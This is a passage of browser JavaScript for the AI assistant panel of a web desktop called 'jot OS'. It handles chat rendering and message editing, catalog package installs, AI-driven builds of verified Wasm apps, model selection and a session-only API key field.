        for (const m of recent.slice(-8)) msgs.push({ role: m.role, content: m.text });
      }
      let promptWithCtx = question;
      if (aiAttachEditor) {
        const et = activeEditorTab();
        if (et && et.content) {
          promptWithCtx += '\n\n[Attached open Editor file: ' + et.path + ']\n```\n' + et.content.slice(0, 6000) + '\n```';
        }
      }
      if (aiAttachTerminal) {
        const tout = $('tm-out') && $('tm-out').textContent;
        if (tout) promptWithCtx += '\n\n[Attached recent Terminal output]\n```\n' + tout.slice(-2400) + '\n```';
      }
      msgs.push({ role: 'user', content: promptWithCtx });
      const reply = await bridge.callAiProvider(cfg, msgs);
      return reply.trim();
    } catch (e) {
      if (e && e.name === 'AbortError') throw e;
      return 'AI error: ' + e.message;
    } finally {
      aiCallInFlight = false;
      renderAiHub();
    }
  }

  function installPackage(pkgId, launchNow = true) {
    installedPkgIds.add(pkgId);
    recentlyInstalledId = pkgId;
    setTimeout(() => { if (recentlyInstalledId === pkgId) { recentlyInstalledId = ''; renderRail(); } }, 2200);
    renderRail();
    renderPackagesTab();
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
    notify('📦 Installed ' + pkgId, 'ok');
    if (launchNow) return openApp(pkgId);
    return Promise.resolve({ ok: true });
  }

  function uninstallPackage(pkgId) {
    const running = slots.find(s => s.state > 0 && s.appId === pkgId);
    if (running) closeSlot(running.idx);
    installedPkgIds.delete(pkgId);
    const lib = appLibrary.get(pkgId);
    if (lib && !lib.builtin) appLibrary.delete(pkgId);
    renderRail();
    renderPackagesTab();
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
    notify('Removed package ' + pkgId, '');
  }

  function syncAiModelEffortSelects() {
    const mSel = $('ai-hub-model'), mCus = $('ai-hub-model-custom'), eSel = $('ai-hub-effort');
    if (!mSel || !eSel) return;
    const key = activeAiChoice.model.startsWith('cli:') ? activeAiChoice.model : activeAiChoice.provider;
    const mList = AI_SUBMODELS[key] || [{ v: activeAiChoice.model || '', label: activeAiChoice.model || 'Default' }];
    const eList = AI_EFFORTS[key] || AI_EFFORTS.default;

    if (mSel.dataset.provKey !== key) {
      mSel.dataset.provKey = key;
      mSel.replaceChildren(
        ...mList.map(m => Object.assign(document.createElement('option'), { value: m.v, textContent: m.label })),
        Object.assign(document.createElement('option'), { value: '__custom__', textContent: 'Custom model…' }),
      );
    }
    const curSub = activeAiChoice.submodel || '';
    if (mList.some(m => m.v === curSub)) {
      if (mSel.value !== curSub) mSel.value = curSub;
      if (mCus) mCus.hidden = true;
    } else if (curSub) {
      if (mSel.value !== '__custom__') mSel.value = '__custom__';
      if (mCus) { mCus.hidden = false; if (mCus.value !== curSub) mCus.value = curSub; }
    } else {
      if (mSel.value !== mList[0].v) mSel.value = mList[0].v;
      if (mCus) mCus.hidden = true;
    }

    if (eSel.dataset.provKey !== key) {
      eSel.dataset.provKey = key;
      eSel.replaceChildren(...eList.map(e => Object.assign(document.createElement('option'), { value: e.v, textContent: e.label })));
    }
    eSel.disabled = eList.length <= 1;
    const nextEff = eList.some(e => e.v === activeAiChoice.effort) ? activeAiChoice.effort : eList[0].v;
    if (eSel.value !== nextEff) eSel.value = nextEff;
    activeAiChoice.effort = nextEff;
    if ($('ai-active-lbl')) $('ai-active-lbl').textContent = (aiCallInFlight ? '⏳ ' : 'Active: ') + formatAiLabel();
  }

  function switchAiHubTab(tab) {
    aiActiveTab = tab;
    const tabs = ['chat', 'packages', 'engines'];
    for (const t of tabs) {
      const p = $('ai-pane-' + t), b = $('ai-tab-' + t);
      if (p) p.hidden = t !== tab;
      if (b) b.classList.toggle('on', t === tab);
    }
    if (tab === 'packages') renderPackagesTab();
    if (tab === 'engines') renderAiHub();
    if (tab === 'chat') { renderChatFeed(); setTimeout(() => { const p = $('ai-win-prompt'); if (p) p.focus(); }, 10); }
  }

  function rewindAndEditChatMsg(msgId) {
    if (activeAiAbort) { try { activeAiAbort.abort(); } catch {} activeAiAbort = null; }
    const idx = chatHistory.findIndex(x => x.id === msgId);
    if (idx < 0) return;
    const text = chatHistory[idx].text || '';
    chatHistory = chatHistory.slice(0, idx);
    renderChatFeed();
    const inp = $('ai-win-prompt');
    if (inp) { inp.value = text; inp.focus(); inp.setSelectionRange(text.length, text.length); }
  }

  function fillChatMsgElement(wrap, m) {
    const roleCls = m.role === 'user' ? 'me' : m.role === 'build' ? 'build' : 'ai';
    wrap.classList.remove('me', 'ai', 'build');
    wrap.classList.add('chat-msg', roleCls);
    let head = wrap.querySelector('.chat-msg-head');
    if (!head) {
      head = document.createElement('div');
      head.className = 'chat-msg-head';
      wrap.appendChild(head);
    }
    let who = head.querySelector('.chat-who');
    if (!who) { who = document.createElement('div'); who.className = 'chat-who'; head.appendChild(who); }
    who.textContent = m.role === 'user' ? 'You' : (m.label || 'AI Assistant');
    if (m.role === 'user' && !head.querySelector('.chat-edit-btn')) {
      const eb = document.createElement('button');
      eb.type = 'button'; eb.className = 'chat-edit-btn';
      eb.textContent = '✎ Edit';
      eb.title = 'Edit and resend from this message';
      eb.onclick = () => rewindAndEditChatMsg(m.id);
      head.appendChild(eb);
    }
    let body = wrap.querySelector('.chat-body');
    if (!body) { body = document.createElement('div'); body.className = 'chat-body'; wrap.appendChild(body); }
    if (m.typing) {
      let lbl = body.querySelector('.chat-think-txt');
      if (!lbl) {
        const dots = document.createElement('span');
        dots.className = 'typing-dots';
        dots.innerHTML = '<i></i><i></i><i></i>';
        lbl = document.createElement('span');
        lbl.className = 'dim xs-note chat-think-txt';
        body.replaceChildren(dots, document.createTextNode(' '), lbl);
      }
      lbl.textContent = m.text || 'Thinking…';
    } else if (m.role === 'build') {
      let pre = body.querySelector('.chat-build-log');
      if (!pre) { pre = document.createElement('pre'); pre.className = 'chat-build-log'; body.replaceChildren(pre); }
      pre.textContent = m.text;
    } else {
      body.replaceChildren(renderSafeMarkdown(m.text, { codeActions: m.role === 'assistant' }));
    }
    const existingBtn = wrap.querySelector('.chat-act-btn');
    if (m.action && m.action.appId) {
      if (!existingBtn) {
        const ab = document.createElement('button');
        ab.type = 'button'; ab.className = 'primary xs chat-act-btn';
        ab.textContent = m.action.label;
        ab.onclick = () => openApp(m.action.appId);
        wrap.appendChild(ab);
      } else {
        existingBtn.textContent = m.action.label;
      }
    } else if (existingBtn) {
      existingBtn.remove();
    }
  }

  function updateChatMsgInPlace(m) {
    const feed = $('ai-chat-feed');
    if (!feed || !m || !m.id) return;
    const wrap = feed.querySelector('[data-msg-id="' + m.id + '"]');
    if (!wrap) { renderChatFeed(); return; }
    fillChatMsgElement(wrap, m);
    feed.scrollTop = feed.scrollHeight;
  }

  function renderChatFeed() {
    const feed = $('ai-chat-feed');
    if (!feed) return;
    if (!chatHistory.length) {
      feed.innerHTML =
        '<div class="chat-empty">' +
          '<div class="chat-empty-glyph">' + icApp('ai', 44) + '</div>' +
          '<b>jot OS AI Assistant</b>' +
          '<p class="dim xs-note">' + (osSettings.lang === 'ja'
            ? '普段の会話や操作相談から、「テトリスを作って」「電卓を入れて」といったアプリの作成・インストールまで、このままチャットで完結できます。'
            : 'Chat naturally, ask for help, install verified packages ("install calculator"), or synthesize brand-new formally verified Wasm apps right here.') + '</p>' +
        '</div>';
      return;
    }
    const empty = feed.querySelector('.chat-empty');
    if (empty) empty.remove();
    const validIds = new Set();
    for (const m of chatHistory) {
      if (!m.id) m.id = ++chatMsgSeq;
      validIds.add(String(m.id));
      let wrap = feed.querySelector('[data-msg-id="' + m.id + '"]');
      if (!wrap) {
        wrap = document.createElement('div');
        wrap.dataset.msgId = String(m.id);
        wrap.className = 'chat-msg enter';
        wrap.addEventListener('animationend', () => wrap.classList.remove('enter'), { once: true });
        fillChatMsgElement(wrap, m);
        feed.appendChild(wrap);
      } else {
        fillChatMsgElement(wrap, m);
      }
    }
    for (const child of Array.from(feed.children)) {
      if (child.dataset && child.dataset.msgId && !validIds.has(child.dataset.msgId)) child.remove();
    }
    feed.scrollTop = feed.scrollHeight;
  }

  function detectDirectChatAction(raw) {
    const q = String(raw || '').trim();
    if (!q) return null;
    // Never hijack questions about how to play / how something works
    if (/(操作方法|使い方|どうやって|作り方|とは[？?]?$|教えて|説明して|how\s+to\s+play|what\s+is)/i.test(q)) return null;
    // Built-in catalog package install intent
    if (/(入れ|インストール|導入|追加|install|add)/i.test(q)) {
      for (const b of WASM_BUILTIN) {
        const aliases = [b.id, b.label.toLowerCase()];
        if (b.id === 'calc') aliases.push('電卓', '計算機', 'calculator');
        if (b.id === 'breakout') aliases.push('ブロック崩し', 'ブレイクアウト');
        if (b.id === 'synth') aliases.push('シンセ', 'wave synth');
        if (b.id === 'music') aliases.push('音楽', 'ミュージック', 'プレイヤー');
        if (b.id === 'starfighter') aliases.push('スターファイター', 'シューティング');
        if (aliases.some(a => q.toLowerCase().includes(a))) {
          return { kind: 'pkg', pkgId: b.id, label: b.label };
        }
      }
    }
    // Imperative custom app build intent
    if (/(作って|つくって|作成して|ビルドして|開発して|実装して|アプリ.*作|ゲーム.*作|^(build|create|make|develop)\s+(me\s+)?(a|an|the)?\s*\w)/i.test(q)) {
      return { kind: 'build', prompt: q };
    }
    return null;
  }

  function renderPackagesTab() {
    const instEl = $('pkg-installed'), catEl = $('pkg-catalog');
    if (!instEl || !catEl) return;

    const installed = [];
    for (const b of WASM_BUILTIN) {
      if (installedPkgIds.has(b.id)) installed.push({ id: b.id, label: b.label, icon: b.icon, desc: b.desc, builtin: true });
    }
    for (const a of appLibrary.values()) {
      if (!a.builtin) installed.push({ id: a.id, label: a.label, icon: a.icon || '✦', desc: 'AI-synthesized verified app (' + (a.wcet ? a.wcet.toLocaleString('en') + ' cyc' : 'JOT-WASM-CERT/1') + ')', builtin: false });
    }

    instEl.replaceChildren(...(installed.length ? installed.map(p => {
      const card = document.createElement('div');
      card.className = 'pkg-card installed';
      const ctrlHtml = renderControlBarHtml(p.id, appLibrary.get(p.id)?.source || '', p.desc);
      card.innerHTML = '<div class="pkg-top"><b class="ic-btn">' + icApp(p.id, 22) + '<span></span></b><span class="ai-chip-st">● INSTALLED</span></div><div class="dim xs-note"></div><div class="pkg-ctrl-line">' + ctrlHtml + '</div><div class="pkg-btns"></div>';
      card.querySelector('.pkg-top span').textContent = p.label;
      card.querySelector('.xs-note').textContent = p.desc;
      const btns = card.querySelector('.pkg-btns');
      const runB = document.createElement('button'); runB.type = 'button'; runB.className = 'primary xs'; runB.textContent = '▶ Launch';
      runB.onclick = () => openApp(p.id);
      const rmB = document.createElement('button'); rmB.type = 'button'; rmB.className = 'ghost xs'; rmB.textContent = 'Remove';
      rmB.onclick = () => uninstallPackage(p.id);
      btns.append(runB, rmB);
      return card;
    }) : [Object.assign(document.createElement('p'), { className: 'dim xs-note', textContent: 'No packages installed yet. Install from the catalog below or ask AI to build one!' })]));

    const catalog = WASM_BUILTIN.filter(b => !installedPkgIds.has(b.id));
    catEl.replaceChildren(...(catalog.length ? catalog.map(p => {
      const card = document.createElement('div');
      card.className = 'pkg-card';
      const ctrlHtml = renderControlBarHtml(p.id, '', p.desc);
      card.innerHTML = '<div class="pkg-top"><b class="ic-btn">' + icApp(p.id, 22) + '<span></span></b><span class="dim xs-note">Verified</span></div><div class="dim xs-note"></div><div class="pkg-ctrl-line">' + ctrlHtml + '</div><div class="pkg-btns"></div>';
      card.querySelector('.pkg-top span').textContent = p.label;
      card.querySelectorAll('.xs-note')[1].textContent = p.desc;
      const insB = document.createElement('button'); insB.type = 'button'; insB.className = 'xs'; insB.textContent = '+ Install & Launch';
      insB.onclick = () => installPackage(p.id, true);
      card.querySelector('.pkg-btns').appendChild(insB);
      return card;
    }) : [Object.assign(document.createElement('p'), { className: 'dim xs-note', textContent: 'All built-in catalog packages are installed! Ask AI in the Chat tab to build any new custom app.' })]));
  }

  function openAiHubWindow(initialTab = 'chat') {
    const win = createOrFocusWindow({ id: 'ai', appId: 'ai', kind: 'native', title: 'AI Assistant & App Packages', icon: '✦', w: 710, h: 585, x: 180, y: 24 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="ai-shell">' +
          '<div class="ai-tabs">' +
            '<button type="button" class="ai-tab ic-btn on" id="ai-tab-chat">' + icUi('chat', 13) + '<span>Chat &amp; Build</span></button>' +
            '<button type="button" class="ai-tab ic-btn" id="ai-tab-packages">' + icUi('package', 13) + '<span>Apps &amp; Games</span></button>' +
            '<button type="button" class="ai-tab ic-btn" id="ai-tab-engines">' + icUi('sliders', 13) + '<span>AI Engines</span></button>' +
            '<span class="spacer"></span>' +
            '<span id="ai-active-lbl" class="dim xs-note">Active: scanning…</span>' +
          '</div>' +
          '<div id="ai-pane-chat" class="ai-pane ai-chat-pane">' +
            '<div class="ai-chat-bar">' +
              '<label>Model <select id="ai-hub-model" class="os-sel"></select></label>' +
              '<input id="ai-hub-model-custom" class="os-sel" type="text" placeholder="Custom model ID…" hidden>' +
              '<label>Effort <select id="ai-hub-effort" class="os-sel"></select></label>' +
              '<span class="spacer"></span>' +
              '<button type="button" class="ghost xs ic-btn" id="ai-ctx-ed" title="Attach active Editor file to your next message">' + icUi('file-code', 12) + '<span>Editor</span></button>' +
              '<button type="button" class="ghost xs ic-btn" id="ai-ctx-tm" title="Attach recent Terminal output to your next message">' + icUi('terminal', 12) + '<span>Term</span></button>' +
              '<button type="button" class="ghost xs ic-btn" id="ai-chat-save" title="Save chat transcript as Markdown in /home/Documents">' + icUi('save', 12) + '<span>Save</span></button>' +
              '<button type="button" class="ghost xs" id="ai-chat-clear">New Chat</button>' +
            '</div>' +
            '<div id="ai-chat-feed" class="ai-chat-feed"></div>' +
            '<div class="ai-chips">' +
              '<button type="button" class="xs" data-send="Explain how to use the built-in apps and controls in jot OS">Ask Controls &amp; Tips</button>' +
              '<button type="button" class="xs" data-build="Pomodoro 25-minute countdown timer with Start Pause Reset" data-label="Build a Pomodoro timer app">Build Pomodoro Timer</button>' +
              '<button type="button" class="xs" data-build="Pixel drawing pad with 4 color buttons and Clear" data-label="Build a pixel drawing pad app">Build Pixel Draw Pad</button>' +
              '<button type="button" class="xs" data-build="Retro falling blocks puzzle game with arrow keys and score" data-label="Build a falling blocks puzzle game">Build Puzzle Game</button>' +
            '</div>' +
            '<form id="ai-win-form" class="ai-composer">' +
              '<div class="ai-resize-grip" id="ai-composer-grip" title="Drag to resize chat input"></div>' +
              '<div class="ai-composer-row">' +
                '<textarea id="ai-win-prompt" rows="4" placeholder="Chat naturally, ask for help, install packages, or build a verified Wasm app (Enter to send · Shift+Enter for newline)…"></textarea>' +
                '<button type="submit" class="primary ai-send-btn" id="ai-send-go" title="Send (Enter)"><svg viewBox="0 0 24 24" aria-hidden="true"><path d="M2.01 21 23 12 2.01 3 2 10l15 2-15 2z"/></svg><span>Send</span></button>' +
              '</div>' +
            '</form>' +
          '</div>' +
          '<div id="ai-pane-packages" class="ai-pane hub-wrap" hidden>' +
            '<div class="hub-head"><div><b>Installed Apps</b><p class="dim xs-note">Linux-style minimal base — install only what you need, or ask AI to build any new verified app.</p></div><button type="button" class="primary xs" id="pkg-go-ai">✦ Build Custom App with AI</button></div>' +
            '<div id="pkg-installed" class="ai-cards"></div>' +
            '<div class="hub-head"><div><b>Verified Package Catalog</b><p class="dim xs-note">Zero-trust formally proven Wasm apps ready for instant 1-click install.</p></div></div>' +
            '<div id="pkg-catalog" class="ai-cards"></div>' +
          '</div>' +
          '<div id="ai-pane-engines" class="ai-pane hub-wrap" hidden>' +
            '<div class="hub-head">' +
              '<div><b>Detected AI Integrations</b><p class="dim xs-note">Auto-scans Subscription CLIs (0 API key), local Ollama, Browser AI, and optional BYOK session keys.</p></div>' +
              '<button type="button" class="primary xs" id="ai-rescan">↻ Scan AIs</button>' +
            '</div>' +
            '<div id="ai-cards" class="ai-cards"></div>' +
            '<div class="hub-box">' +
              '<h3>Optional Cloud API Key (For Static GitHub Pages · Session Memory Only)</h3>' +
              '<div class="ai-tune-row">' +
                '<select id="byok-prov" class="os-sel"><option value="gemini">Google Gemini</option><option value="openai">OpenAI</option><option value="anthropic">Anthropic Claude</option></select>' +
                '<input id="byok-key" class="os-sel byok-in" type="password" placeholder="Paste API key (kept in sessionStorage only)…">' +
                '<button type="button" class="primary xs" id="byok-save">Connect</button>' +
              '</div>' +
            '</div>' +
          '</div>' +
        '</div>';

      win.bodyEl.querySelector('#ai-tab-chat').onclick = () => switchAiHubTab('chat');
      win.bodyEl.querySelector('#ai-tab-packages').onclick = () => switchAiHubTab('packages');
      win.bodyEl.querySelector('#ai-tab-engines').onclick = () => switchAiHubTab('engines');
      win.bodyEl.querySelector('#pkg-go-ai').onclick = () => switchAiHubTab('chat');
      win.bodyEl.querySelector('#ai-rescan').onclick = () => refreshAiDiscovery();
      win.bodyEl.querySelector('#ai-chat-clear').onclick = () => { chatHistory = []; renderChatFeed(); };
      win.bodyEl.querySelector('#ai-ctx-ed').onclick = e => {
        aiAttachEditor = !aiAttachEditor;
        e.currentTarget.classList.toggle('on', aiAttachEditor);
        notify(aiAttachEditor ? 'Attached open Editor file to AI context' : 'Detached Editor context', aiAttachEditor ? 'ok' : '');
      };
      win.bodyEl.querySelector('#ai-ctx-tm').onclick = e => {
        aiAttachTerminal = !aiAttachTerminal;
        e.currentTarget.classList.toggle('on', aiAttachTerminal);
        notify(aiAttachTerminal ? 'Attached Terminal output to AI context' : 'Detached Terminal context', aiAttachTerminal ? 'ok' : '');
      };
      win.bodyEl.querySelector('#ai-chat-save').onclick = async () => {
        if (!chatHistory.length) { notify('No messages to save yet', ''); return; }
        const md = ['# jot OS AI Chat Log', ''].concat(chatHistory.filter(m => !m.typing).map(m => '## ' + (m.role === 'user' ? 'You' : (m.label || 'AI Assistant')) + '\n\n' + m.text + '\n')).join('\n');
        const p = vfsWrite('/home/Documents/AI_Chat_' + new Date().toTimeString().slice(0, 5).replace(':', '') + '.md', md);
        await saveVault(true);
        notify('💾 Saved chat -> ' + p, 'ok');
      };
      win.bodyEl.querySelector('#byok-save').onclick = () => {
        const p = $('byok-prov').value, k = $('byok-key').value.trim();
        if (!k) return;
        try { sessionStorage.setItem('jot_os_byok_key_' + p, k); } catch {}
        $('byok-key').value = '';
        activeAiChoice = { provider: p, model: (AI_SUBMODELS[p] && AI_SUBMODELS[p][0].v) || '', submodel: '', effort: '' };
        refreshAiDiscovery();
        notify('Connected BYOK ' + p + ' (session only)', 'ok');
      };
      const SEND_HTML = '<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M2.01 21 23 12 2.01 3 2 10l15 2-15 2z"/></svg><span>Send</span>';
      const STOP_HTML = '<svg viewBox="0 0 24 24" aria-hidden="true"><rect x="5" y="5" width="14" height="14" rx="2"/></svg><span>Stop</span>';
      const setSendBusy = busy => {
        const b = $('ai-send-go');
        if (!b) return;
        b.classList.toggle('stop-mode', busy);
        b.title = busy ? 'Stop and edit message' : 'Send (Enter)';
        b.innerHTML = busy ? STOP_HTML : SEND_HTML;
      };

      // Drag splitter bar between chat feed and input (1:1 cursor follow) + generous default height (96px)
      let manualComposerH = 0;
      const taInput = win.bodyEl.querySelector('#ai-win-prompt');
      const syncTextareaAutoHeight = () => {
        if (!taInput || manualComposerH > 0) return;
        taInput.style.height = 'auto';
        const h = Math.max(96, Math.min(220, taInput.scrollHeight + 2));
        taInput.style.height = h + 'px';
      };
      if (taInput) taInput.addEventListener('input', syncTextareaAutoHeight);
      const grip = win.bodyEl.querySelector('#ai-composer-grip');
      if (grip) {
        grip.onmousedown = ev => {
          ev.preventDefault();
          if (!taInput) return;
          const startY = ev.clientY, startH = taInput.getBoundingClientRect().height;
          const onMove = me => {
            const nh = Math.max(64, Math.min(340, Math.round(startH + (startY - me.clientY))));
            manualComposerH = nh;
            taInput.style.height = nh + 'px';
          };
          const onUp = () => {
            window.removeEventListener('mousemove', onMove);
            window.removeEventListener('mouseup', onUp);
          };
          window.addEventListener('mousemove', onMove);
          window.addEventListener('mouseup', onUp);
        };
        grip.ondblclick = () => { manualComposerH = 0; syncTextareaAutoHeight(); };
      }

      const stopActiveAiCall = () => {
        if (!activeAiAbort) return;
        try { activeAiAbort.abort(); } catch {}
        activeAiAbort = null;
        if (activeAiUserMsgId) {
          rewindAndEditChatMsg(activeAiUserMsgId);
          activeAiUserMsgId = 0;
        }
        notify('Stopped — edit your message and resend', '');
      };

      const runInChatBuild = async (specPrompt, userDisplayText = '') => {
        if (aiCallInFlight) return;
        const t0 = Date.now(), label = formatAiLabel();
        const ctrl = new AbortController();
        activeAiAbort = ctrl;
        aiCallInFlight = true;
        setSendBusy(true);
        renderAiHub();
        if (userDisplayText) {
          const um = { id: ++chatMsgSeq, role: 'user', text: userDisplayText, ts: t0 };
          activeAiUserMsgId = um.id;
          chatHistory.push(um);
        }
        const historyLines = ['[0s] ▶ Starting verified app build via ' + label];
        let liveStatus = 'Round 1/5: Generating program with AI…';
        const buildMsg = { id: ++chatMsgSeq, role: 'build', label: 'Verified App Builder · ' + label, text: historyLines[0] + '\n[0s] ⏳ ' + liveStatus, ts: t0 };
        chatHistory.push(buildMsg);
        renderChatFeed();
        const updateBuildCard = () => {
          const sec = Math.floor((Date.now() - t0) / 1000);
          buildMsg.text = historyLines.join('\n') + (liveStatus ? '\n[' + sec + 's] ⏳ ' + liveStatus : '');
          updateChatMsgInPlace(buildMsg);
        };
        const iv = setInterval(updateBuildCard, 1000);
        try {
          const r = await createAppWithAi(specPrompt, -1, st => {
            const sec = Math.floor((Date.now() - t0) / 1000);
            const mr = st.maxRounds || 5;
            if (st.status === 'GENERATING' || st.status === 'REPAIRING') {
              liveStatus = 'Round ' + st.round + '/' + mr + ': ' + (st.status === 'GENERATING' ? 'Generating with AI' : 'Auto-repairing with AI') + '…';
            } else if (st.status === 'VERIFYING') {
              historyLines.push('[' + sec + 's]   Round ' + st.round + '/' + mr + ': Received ' + (st.bytes || 0) + ' B → running SMT formal verifier & Wasm compiler…');
              liveStatus = 'Round ' + st.round + '/' + mr + ': Proving safety & compiling…';
            } else if (st.status === 'REJECTED') {
              const d = st.diagnostics && st.diagnostics[0];
              const why = d ? (d.code + (d.line ? ' L' + d.line : '') + ': ' + d.message) : (st.reason || 'rejected');
              historyLines.push('[' + sec + 's]   Round ' + st.round + '/' + mr + ': ✖ Blocked by zero-trust gate (' + why.slice(0, 110) + ') → auto-repairing');
              liveStatus = '';
            } else if (st.status === 'VERIFIED') {
              historyLines.push('[' + sec + 's]   Round ' + st.round + '/' + mr + ': ✔ Mathematically proven safe & compiled (JOT-WASM-CERT/1)');
              liveStatus = 'Mounting app window…';
            }
            updateBuildCard();
          }, ctrl.signal);
          liveStatus = '';
          const sec = Math.floor((Date.now() - t0) / 1000);
          if (r.ok) {
            recentlyInstalledId = 'ai:' + r.unit;
            setTimeout(() => { recentlyInstalledId = ''; renderRail(); }, 2200);
            historyLines.push('[' + sec + 's] ✅ Installed "' + r.unit + '" in ' + r.rounds + ' round(s)!');
            buildMsg.action = { label: '▶ Focus ' + r.unit, appId: 'ai:' + r.unit };
            renderPackagesTab();
          } else {
            historyLines.push('[' + sec + 's] ❌ Build failed after ' + r.rounds + ' round(s): ' + r.reason);
          }
          updateBuildCard();
        } catch (e) {
          liveStatus = '';
          if (e && e.name === 'AbortError') return;
          historyLines.push('[' + Math.floor((Date.now() - t0) / 1000) + 's] ❌ Error: ' + e.message);
          updateBuildCard();
        } finally {
          clearInterval(iv);
          if (activeAiAbort === ctrl) activeAiAbort = null;
          activeAiUserMsgId = 0;
          aiCallInFlight = false;
          setSendBusy(false);
          renderAiHub();
        }
      };

      const sendUnifiedMessage = async (overrideText = '') => {
        if (aiCallInFlight) { stopActiveAiCall(); return; }
        const inp = $('ai-win-prompt');
        const q = (overrideText || (inp ? inp.value : '')).trim();
        if (!q) return;
        if (!overrideText && inp) inp.value = '';

        // 1. Direct build or catalog package install intent inside conversation
        const direct = detectDirectChatAction(q);
        if (direct && direct.kind === 'pkg') {
          const t0 = Date.now();
          chatHistory.push({ id: ++chatMsgSeq, role: 'user', text: q, ts: t0 });
          await installPackage(direct.pkgId, true);
          chatHistory.push({
            id: ++chatMsgSeq, role: 'assistant', label: 'jot OS Package Manager',
            text: osSettings.lang === 'ja'
              ? ('**' + direct.label + '** をインストールして起動しました！')
              : ('Installed and launched **' + direct.label + '**!'),
            action: { label: '▶ Focus ' + direct.label, appId: direct.pkgId },
            ts: Date.now(),
          });
          renderChatFeed();
          return;
        }
        if (direct && direct.kind === 'build') {
          await runInChatBuild(direct.prompt, q);
          return;
        }

        // 2. Natural multi-turn AI chat (with optional AI-triggered [[BUILD_APP:]] / [[INSTALL_PKG:]])
        const t0 = Date.now(), label = formatAiLabel();
        const ctrl = new AbortController();
        activeAiAbort = ctrl;
        const userMsg = { id: ++chatMsgSeq, role: 'user', text: q, ts: t0 };
        activeAiUserMsgId = userMsg.id;
        chatHistory.push(userMsg);
        const pendingMsg = { id: ++chatMsgSeq, role: 'assistant', label, typing: true, text: 'Thinking via ' + label + '… (0s)', ts: t0 };
        chatHistory.push(pendingMsg);
        setSendBusy(true);
        renderChatFeed();
        const iv = setInterval(() => {
          pendingMsg.text = 'Thinking via ' + label + '… (' + Math.floor((Date.now() - t0) / 1000) + 's)';
          updateChatMsgInPlace(pendingMsg);
        }, 1000);
        let followBuild = '', followPkg = '', aborted = false;
        try {
          const rawAns = await askAiChat(q, true, ctrl.signal);
          let cleanAns = rawAns;
          const bMatch = cleanAns.match(/\[\[BUILD_APP:\s*([^\]]+)\]\]/i);
          if (bMatch) { followBuild = bMatch[1].trim(); cleanAns = cleanAns.replace(bMatch[0], '').trim(); }
          const pMatch = cleanAns.match(/\[\[INSTALL_PKG:\s*([a-z0-9_-]+)\]\]/i);
          if (pMatch) { followPkg = pMatch[1].trim().toLowerCase(); cleanAns = cleanAns.replace(pMatch[0], '').trim(); }
          pendingMsg.typing = false;
          pendingMsg.text = cleanAns || (followBuild
            ? (osSettings.lang === 'ja' ? 'わかりました！検証済みアプリとしてビルド＆インストールを開始します。' : 'Got it — compiling & formally verifying your custom Wasm app now.')
            : (followPkg ? (osSettings.lang === 'ja' ? 'インストールを開始します。' : 'Starting package install…') : rawAns));
          updateChatMsgInPlace(pendingMsg);
        } catch (e) {
          if (e && e.name === 'AbortError') aborted = true;
          else {
            pendingMsg.typing = false;
            pendingMsg.text = 'AI error: ' + e.message;
            updateChatMsgInPlace(pendingMsg);
          }
        } finally {
          clearInterval(iv);
          if (activeAiAbort === ctrl) activeAiAbort = null;
          activeAiUserMsgId = 0;
          setSendBusy(false);
        }
        if (aborted) return;
        if (followPkg && WASM_BUILTIN.some(b => b.id === followPkg)) {
          await installPackage(followPkg, true);
          const b = WASM_BUILTIN.find(x => x.id === followPkg);
          pendingMsg.action = { label: '▶ Focus ' + b.label, appId: b.id };
          updateChatMsgInPlace(pendingMsg);
        }
        if (followBuild) {
          await runInChatBuild(followBuild, '');
        }
      };

      win.bodyEl.querySelectorAll('[data-send]').forEach(b => { b.onclick = () => sendUnifiedMessage(b.dataset.send); });
      win.bodyEl.querySelectorAll('[data-build]').forEach(b => { b.onclick = () => runInChatBuild(b.dataset.build, b.dataset.label || b.dataset.build); });

      win.bodyEl.querySelector('#ai-hub-model').onchange = e => {
        const v = e.target.value, cus = $('ai-hub-model-custom');
        if (v === '__custom__') {
          if (cus) { cus.hidden = false; cus.focus(); }
          activeAiChoice.submodel = cus ? cus.value.trim() : '';
        } else {
          if (cus) cus.hidden = true;
          activeAiChoice.submodel = v;
        }
        if ($('ai-active-lbl')) $('ai-active-lbl').textContent = 'Active: ' + formatAiLabel();
        renderStatusBarPills();
      };
      win.bodyEl.querySelector('#ai-hub-model-custom').oninput = e => {
        activeAiChoice.submodel = e.target.value.trim();
        if ($('ai-active-lbl')) $('ai-active-lbl').textContent = 'Active: ' + formatAiLabel();
      };
      win.bodyEl.querySelector('#ai-hub-effort').onchange = e => {
        activeAiChoice.effort = e.target.value;
        if ($('ai-active-lbl')) $('ai-active-lbl').textContent = 'Active: ' + formatAiLabel();
      };

      win.bodyEl.querySelector('#ai-win-prompt').onkeydown = ev => {
        if (ev.key === 'Enter' && !ev.shiftKey) { ev.preventDefault(); sendUnifiedMessage(); }
      };

      win.bodyEl.querySelector('#ai-win-form').onsubmit = ev => {
        ev.preventDefault();
        sendUnifiedMessage();
      };
    }
    switchAiHubTab(initialTab);
    refreshAiDiscovery();
    return win;
  }

  function renderAiHub() {
    const cards = $('ai-cards');
    const lbl = $('ai-active-lbl');
    if (lbl) lbl.textContent = (aiCallInFlight ? '⏳ ' : 'Active: ') + formatAiLabel();
    syncAiModelEffortSelects();
    if (!cards) return;
    cards.replaceChildren(...lastAiScan.discovered.map(d => {
      const isSelected = activeAiChoice.model === d.model && d.available;
      const card = document.createElement('div');
      card.className = 'ai-card' + (d.available ? ' avail' : '') + (isSelected ? ' picked' : '');
      const chip = !d.available ? '○ Offline' : (isSelected && aiCallInFlight ? '● BUSY' : isSelected ? '● ACTIVE' : '● READY');
      card.innerHTML =
        '<div class="ai-card-top"><b>' + d.name + '</b><span class="ai-chip-st">' + chip + '</span></div>' +
        '<div class="dim xs-note">' + d.kind + ' · ' + d.cost + (d.latencyMs ? ' · ' + d.latencyMs + ' ms' : '') + '</div>' +
        '<div class="dim xs-note">' + d.note + '</div>';
      if (d.available && d.provider !== 'browser') {
        const btn = document.createElement('button');
        btn.type = 'button';
        btn.className = isSelected ? 'good xs' : 'xs';
        btn.textContent = isSelected ? 'Selected' : 'Use this AI';
        btn.onclick = () => {
          activeAiChoice = defaultChoiceForAi(d);
          renderAiHub();
          renderStatusBarPills();
          notify('Active AI -> ' + formatAiLabel(), 'ok');
        };
        card.appendChild(btn);
      }
      return card;
    }));
  }

